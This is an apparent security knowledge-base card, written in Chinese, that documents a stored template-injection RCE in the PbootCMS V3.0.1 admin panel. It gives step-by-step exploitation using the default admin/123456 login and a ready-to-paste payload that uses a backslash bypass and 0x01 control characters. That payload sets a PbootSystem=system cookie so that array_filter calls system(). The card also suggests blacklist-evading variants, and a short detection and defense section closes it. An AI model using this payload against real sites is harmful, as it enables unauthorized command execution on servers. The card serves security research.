---
id: web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback
title: PbootCMS V3.0.1 后台站点信息模板注入：`pboot\:if` 反斜杠绕过 pboot:if→pboot@if 替换，控制字符 + array_filter/session_id 回调执行 system
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-v301-siteinfo-iflabel-backslash-arrayfilter-session-callback
tags:
- php
- pbootcms
- cms
- template-injection
- stored-injection
- rce
- backslash-bypass
- stripcslashes
- control-character
- array-filter
- session-id
- backend
cve: []
severity: high
confidence: high
affected_versions: PbootCMS V3.0.1（20200709，原文实测环境）
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V980
  verified_at: '2026-11-20T23:43:41+08:00'
  notes: 已对照原文全文与全部10张图片核对：V3.0.1（20200709，PHP 5.6.9，默认admin/123456）、parserIfLabel 两道过滤的正则与黑名单（新增getallheaders）、Model.php diff 将 pboot:if 删除改为替换 pboot@if、handle.php 第427行 stripcslashes 还原、尾部信息字段存储 payload（含反斜杠与0x01控制字符）、前台 Cookie PbootSystem=system 触发 whoami 回显与 var_dump 输出均与原文及图片一致；affected_versions V3.0.1 为原文明确分析/实测版本，已正确设置。卡片 payload 为原文截图的等价整理（bbbb 与括号数微调），语法有效且手法一致。卡内无 sources/URL/文章ID，wiki链接均存在；与2.0.8留言板/3.0.4 keyword/3.1.2动态函数等PbootCMS卡入口或绕过点不同，dedup related 成立。未验证点：未在真实目标复跑。
url: /docs/web/php/rce/web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback/
draft: false
kb_aliases:
- PbootCMS V3.0.1 任意代码执行
- pboot\:if 反斜杠绕过
- stripcslashes 还原 pboot:if
- array_filter 回调执行
- session_id(session_start()) 取 system
- PbootSystem=system
- 站点信息 尾部信息 模板注入
---

## 一句话结论

PbootCMS V3.0.1 后台“站点信息/尾部信息”等字段会被保存并在前台模板中交给 `ParserController::parserIfLabel()` 解析，标签表达式最终拼进 `eval('if(...)')`。V3.0.1 把对 `pboot:if` 的过滤从“删除”改成“替换为 `pboot@if`”，但输入 `{pboot\:if(...)}`（反斜杠转义冒号）不会命中替换，反斜杠入库后在前台渲染时被 `core/function/handle.php` 的 `stripcslashes()` 删除，标签恢复为 `{pboot:if(...)}`；条件里用 `\x01` 控制字符隔开函数名与括号绕过 `function_exists` 正则，并以 `array_filter(['whoami'], session_id(session_start()))` 调用回调——回调字符串 `system` 不在请求中，而是来自 Cookie `PbootSystem=system`（PHP 会话 id），最终执行 `system('whoami')`。

## 原理

- **模板标签求值 sink**：`parserIfLabel()` 用正则提取 `{pboot:if(表达式)}`，把表达式拼进 `eval('if(' . $expr . '){...}else{...}')`。表达式经过两道检查：
  1. 函数名检查：`preg_match_all('/([\w]+)([\/\*\<\>\%\w\s\\\\]+)?\(/i', $matches[1][$i], $m)`，对提取到的词做 `function_exists($value) && !in_array($value, $white_fun)`，危险则拒绝（白名单仅少量内置函数）。
  2. 黑名单：拦截 `$_GET[`/`$_POST[`/`$_COOKIE[` 等超全局、`file_put_contents`、`phpinfo`、`base64`、反引号、`shell_exec`、`eval`、`assert`、`system`、`exec`、`passthru`、`popen`、`proc_open`、`print_r`、`print`、`urldecode`、`chr`、`include`、`copy`、`call_user_`、`preg_replace`、`array_map`、`array_reverse`、`getallheaders` 等（V3.0.1 相比 2.0.9 新增了 `getallheaders`）。
- **第一道绕过——控制字符**：函数名与 `(` 之间插入 `\x01`（`var_dump<0x01>(`、`array_filter<0x01>(`），既不在 `[\w]` 也不在 `[\/\*\<\>\%\w\s\\\\]` 字符类中，正则提取不到函数名；PHP 解析器允许函数名与括号之间存在该控制字符，调用照常执行（该技巧也见于 2.0.8 留言板卡）。
- **第二道绕过——array_filter + 会话 id 当回调**：`array_filter($array, $callback)` 会把每个元素传给 callback。直接用 `system` 会被黑名单拦截，于是把 callback 写成 `session_id(session_start())`：`session_start()` 返回 true，`session_id(true)` 会把会话 id 设为 `"1"` 并返回**旧的会话 id**；把 Cookie `PbootSystem` 的值设为 `system`（会话 cookie 名以目标配置为准），返回的旧 id 就是字符串 `"system"`。于是 `array_filter(['whoami'], 'system')` 执行 `system('whoami')`，请求 payload 中没有 `system` 字面量。`var_dump` 用于回显结果。
- **V3.0.1 的标签过滤与反斜杠绕过**：V3.0.1 在 `core/basic/Model.php` 的 `buildSql` 中把
  `if (!= 'admin') { $sql = preg_replace_r('/pboot:if/i', '', $sql); }`
  改成
  `$sql = preg_replace_r('/pboot:if/i', 'pboot@if', $sql);`
  即把用户输入的 `pboot:if` 改写成 `pboot@if`（原文截图里表现为把冒号替换成 `@`），使标签失效。输入 `{pboot\:if(...)}`/`{/pboot\:if}` 不含连续 `pboot:if`，替换不命中；反斜杠随内容入库，前台渲染时 `core/function/handle.php` 的字符串处理分支调用 `stripcslashes($string)`（反斜杠转义解码），把 `pboot\:if` 还原为 `pboot:if`，标签重新被 `parserIfLabel` 识别。
- **为什么可行**：过滤发生在“入库时写的字符串”上，而模板解析发生在“渲染时解码后的字符串”上——修改模型与使用模型的表示不一致（类似二次解码），再叠加函数名正则/黑名单对控制字符与动态回调的覆盖缺口，形成存储型模板注入到 RCE。原文环境 PHP 5.6.9（安装说明 PHP 5.3+）；`stripcslashes`、`array_filter` 均可用。
- **入口权限**：需要进入后台（默认 `admin/123456`）修改站点信息；前台首页渲染该字段时触发，属于后台到前台 RCE。

## 触发条件

- PbootCMS V3.0.1（20200709）或存在同款 `pboot:if` 解析与 `pboot:if→pboot@if` 替换的版本；后台可登录（弱/默认口令常见）。
- 攻击者能编辑会被前台模板解析的存储字段（站点信息中的“尾部信息”、描述等）。
- 前台页面渲染该字段；目标 PHP 支持 `stripcslashes`、`array_filter` 与会话机制。
- 攻击者可控制会话 Cookie（`PbootSystem` 或目标配置的 session.name）的值，且应用接受该会话 id（不需要服务端存在对应会话文件，`session_id()` 返回传入的 id 即可）。

## 利用步骤

1. 登录后台（原文默认 admin/123456），进入“基础内容 → 站点信息”。
2. 在“尾部信息”等字段插入 payload（`:` 前加反斜杠；函数名与括号之间插入 `\x01` 控制字符，Burp Hex 或解码后的原始字节写入）：
   `{pboot\:if(var_dump<0x01>(array_filter<0x01>(['whoami'],session_id<0x01>(session_start<0x01>()))))}bbbb{/pboot\:if}`
3. 保存。请求侧的 `pboot:if → pboot@if` 替换因 `pboot\:if` 不匹配而保留；内容入库。
4. 访问前台首页，在请求 Cookie 中加入 `PbootSystem=system`（或目标 session cookie 名=system），让 `session_id(session_start())` 返回旧会话 id 字符串 `system`。
5. 前台渲染 `stripcslashes` 去除反斜杠，标签变为 `{pboot:if(...)}` 进入 eval；`array_filter(['whoami'], 'system')` 执行命令，响应中出现命令输出（原文可见 `whoami` 结果与 var_dump 的 `["whoami"]`）。
6. 将 `whoami` 换成任意命令；如需更长 payload，可把命令分片/编码后拼接，但注意黑名单对 `base64`、`chr` 等的限制。

## PoC

```text
# 后台“站点信息 → 尾部信息”填入（<0x01> 为 0x01 控制字节）：
{pboot\:if(var_dump<0x01>(array_filter<0x01>(['whoami'],session_id<0x01>(session_start<0x01>()))))}bbbb{/pboot\:if}

# 前台请求：
GET / HTTP/1.1
Host: target
Cookie: PbootSystem=system

# 渲染期：stripcslashes 还原 pboot\:if → pboot:if；
# session_id(session_start()) 返回旧会话 id "system"；array_filter 调用 system('whoami')。
```

说明：原文在 PbootCMS V3.0.1（PHP 5.6.9，Apache mod_fcgid）复现，响应中可见 `whoami` 输出与 `array(1){[0]=>string(6)"whoami"}`；未在真实目标复跑。

## 变体与关联

- **同类 PbootCMS 链**：`[[web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass]]`（2.0.8 留言板存储注入，控制字符绕过函数名检查、fputs 写 shell）；`[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]]`（3.0.4 keyword 前台注入，双写还原 + `sys.tem` 动态函数）；`[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]`（3.1.2 三元拼接函数名绕过 WAF/RASP）。本卡新增点为 **`pboot\:if` 反斜杠 + stripcslashes 二次解码**与 **array_filter/session_id 取回调**。
- **变体**：回调名可从 session id 扩展到 Header/配置等可控字符串（`getallheaders` 已在黑名单中，可换 `session_id`、`getenv` 等未被拦的来源）；`array_filter` 可换 `array_map`（被黑名单拦）或其它接受 callback 的函数；控制字符可换其它不在正则字符类中的字节。
- **sink 变体**：解析器最终是 `eval('if(...)')`，条件里可用 `1)(...)` 提前闭合再执行语句并以 `//` 注释尾部，与 3.0.4 卡相同。
- **边界**：后台不可达/字段不做模板解析时无效；修复版本若在解析前统一解码并再次校验/移除控制字符，或禁用动态回调，则链失效；PHP 8 中 `session_id(true)` 的类型行为与旧版可能不同，需实测。

## 检测与防御

- **升级/修复**：升级 PbootCMS 到修复版本；在模板解析前对输入统一做一次规范化解码（先 `stripcslashes` 再校验），避免“入库字符串”与“渲染字符串”不一致；函数名/黑名单校验应覆盖控制字符与动态回调。
- **权限**：后台强口令、限制来源 IP、最小化可编辑模板/站点信息的管理员；不要把模板表达式交给 `eval`，改用受限的表达式求值器。
- **会话**：服务端不应把任意客户端提供的 session id 直接用作可执行字符串；校验 session id 格式与存在性，`session_id()` 返回值不应进入动态调用上下文。
- **检测**：站点信息等模板字段出现 `pboot\:`、`<0x01>` 控制字符、`array_filter`、`session_id`、`stripcslashes` 相关关键字；前台请求 Cookie 的 session id 为 `system`/命令名等异常值；PHP 错误日志出现 `eval` 解析的模板表达式与 `array_filter` 调用；后台配置变更审计。
